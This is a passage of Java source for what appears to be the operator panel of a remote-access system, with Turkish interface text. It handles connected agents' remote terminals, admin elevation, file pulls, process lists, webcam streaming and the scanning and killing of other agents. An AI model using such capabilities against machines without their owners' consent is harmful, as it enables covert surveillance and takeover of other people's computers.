                    ui.append("İşlem başarısız: " + Msg.get(m, "error", "?"));
                }
            }
            case "terminal_ack" -> {
                String tid = Msg.get(m, "id", "");
                if ("true".equals(Msg.get(m, "ok", "false"))) {
                    ui.onTerminalOpened(tid, Msg.get(m, "shell", "cmd"),
                            "true".equals(Msg.get(m, "admin", "false")));
                } else {
                    ui.onTerminalError(tid, Msg.get(m, "error", "bilinmeyen hata"));
                }
            }
            case "terminal_output" -> {
                String tid = Msg.get(m, "id", "");
                ui.onTerminalOutput(tid, Msg.get(m, "stream", "stdout"),
                        Msg.get(m, "data", ""));
            }
            case "admin_elevation_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String status = Msg.get(m, "status", "");
                String detail = Msg.get(m, "detail", Msg.get(m, "error", ""));
                ui.append(ok
                        ? "YÜKSELTME " + status.toUpperCase() + " — " + detail
                        : "Yükseltme başarısız — " + detail);
                if (ok) reArmAfterElevation();
            }
            case "file_pull_ack" -> onPullAck(m);
            case "file_pull_chunk" -> onPullChunk(m);
            case "proc_list" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Görev listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showProcs(Msg.get(m, "lines", ""));
            }
            case "device_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Aygıt listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showDevices(Msg.get(m, "lines", ""));
            }
            case "cam_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Kamera listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                java.util.List<String> camNames = new java.util.ArrayList<>();
                for (String e : Msg.get(m, "cameras", "").split("\n")) {
                    if (!e.isBlank()) camNames.add(e.trim());
                }
                ui.setCameras(camNames);
            }
            case "cam_stream" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Kamera: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showCameraFrame(Msg.get(m, "data", ""));
            }
            case "agent_scan_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    ui.append("Tarama başarısız: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showAgentScanResults(Msg.get(m, "lines", ""), Msg.get(m, "self_pid", ""));
            }
            case "agent_kill_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    ui.append("İmha başarısız: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.append("İmha sonuçları:\n" + Msg.get(m, "results", ""));
            }
            default -> ui.append("[msg] " + text);
        }
    }

    /** Sunucudan gelen agent_list'i işler (makine kayıt defteri + çevrimiçi durum). */
    private void handleAgentList(String text) {
        List<String> ids = extractArray(text, "agents");
        // Yükseltme sonrası: hedef listede geri belirirse kullanıcıya net sinyal.
        if (elevReplacePending) {
            boolean nowHas = ids.contains(toAgent());
            if (nowHas && !lastListHadTarget) {
                ui.append("Yeni (yönetici) kopya listede — otomatik bağlantı sürüyor...");
            }
            lastListHadTarget = nowHas;
        }
        // önce hepsini çevrimdışı say; listedekileri yeniden çevrimiçi işaretle
        for (Machine mc : machines.values()) mc.online = false;
        // info: "id|host|ip;... "
        String info = "";
        try {
            int qi = text.indexOf("\"info\"");
            if (qi >= 0) {
                int ci = text.indexOf(':', qi);
                String rest = text.substring(ci + 1).trim();
                if (rest.startsWith("\"")) {
                    int q2 = rest.indexOf('"', 1);
                    info = rest.substring(1, q2 > 0 ? q2 : rest.length());
                }
            }
        } catch (Exception ignored) {
        }
        Map<String, String> infos = new LinkedHashMap<>();
        for (String entry : info.split(";")) {
            String[] p = entry.split("\\|", -1);
            if (p.length >= 3) infos.put(p[0], p[1] + "|" + p[2]);
        }
        for (String id : ids) {
            String ih = infos.get(id);
            String host = "?";
            String ip = "?";
            if (ih != null) {
                String[] p = ih.split("\\|", -1);
                if (p.length >= 2) { host = strOr(p[0]); ip = strOr(p[1]); }
            }
            Machine mc = machines.get(id);
            if (mc == null) {
                mc = new Machine(id, host, ip);
                machines.put(id, mc);
            }
            mc.host = host;
            mc.ip = ip;
            mc.online = true;
            mc.lastSeen = System.currentTimeMillis();
        }
        saveMachines();
        agents.clear();
        agents.addAll(ids);
        ui.refreshAgents(ids);
        ui.updateMachines(machines.values());
        ui.append("Bağlı agent'lar: " + (ids.isEmpty() ? "yok" : String.join(", ", ids)));
        // refreshAgents seçimi EDT'de yapar; hedef set edildikten sonra oto onay dene.
        SwingUtilities.invokeLater(this::maybeAutoReapprove);
    }

    private static String strOr(String v) {
        return (v == null || v.isBlank() || "?".equals(v)) ? "—" : v;
    }

    /** "key":[...] dizisini düz metinden çıkarır. */
    private static List<String> extractArray(String json, String key) {
        List<String> out = new ArrayList<>();
        try {
            int idx = json.indexOf("\"" + key + "\"");
            if (idx < 0) return out;
            int br = json.indexOf('[', idx);
            if (br < 0) return out;
            int end = json.indexOf(']', br);
            if (end < 0) return out;
            String inner = json.substring(br + 1, end);
            for (String part : inner.split(",")) {
                String v = part.trim().replace("\"", "").trim();
                if (!v.isEmpty()) out.add(v);
            }
        } catch (Exception ignored) {
        }
        return out;
    }

    private static String sanitize(String name) {
        if (name == null || name.isEmpty()) return "file.bin";
        String n = name.replace('\\', '/');
        int i = n.lastIndexOf('/');
        return i >= 0 ? n.substring(i + 1) : n;
    }

    private static int parseInt(String s, int dflt) {
        try {
            return Integer.parseInt(s.trim());
        } catch (Exception e) {
            return dflt;
        }
    }

    private static String escapeJson(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder();
        for (char c : s.toCharArray()) {
            switch (c) {
                case '"' -> sb.append("\\\"");
                case '\\' -> sb.append("\\\\");
                case '\n' -> sb.append("\\n");
                case '\r' -> sb.append("\\r");
                case '\t' -> sb.append("\\t");
                default -> sb.append(c);
            }
        }
        return sb.toString();
    }

    public static void main(String[] args) {
        String url = null;
        String id = null;
        for (int i = 0; i < args.length; i++) {
            if (args[i].equals("--url") && i + 1 < args.length) url = args[++i];
            else if (args[i].equals("--id") && i + 1 < args.length) id = args[++i];
        }
        PanelMain app = new PanelMain(url, id);
        app.startKeepalive();
        app.startConnectionGuard();
        app.ui.buildAndShow();
    }
}
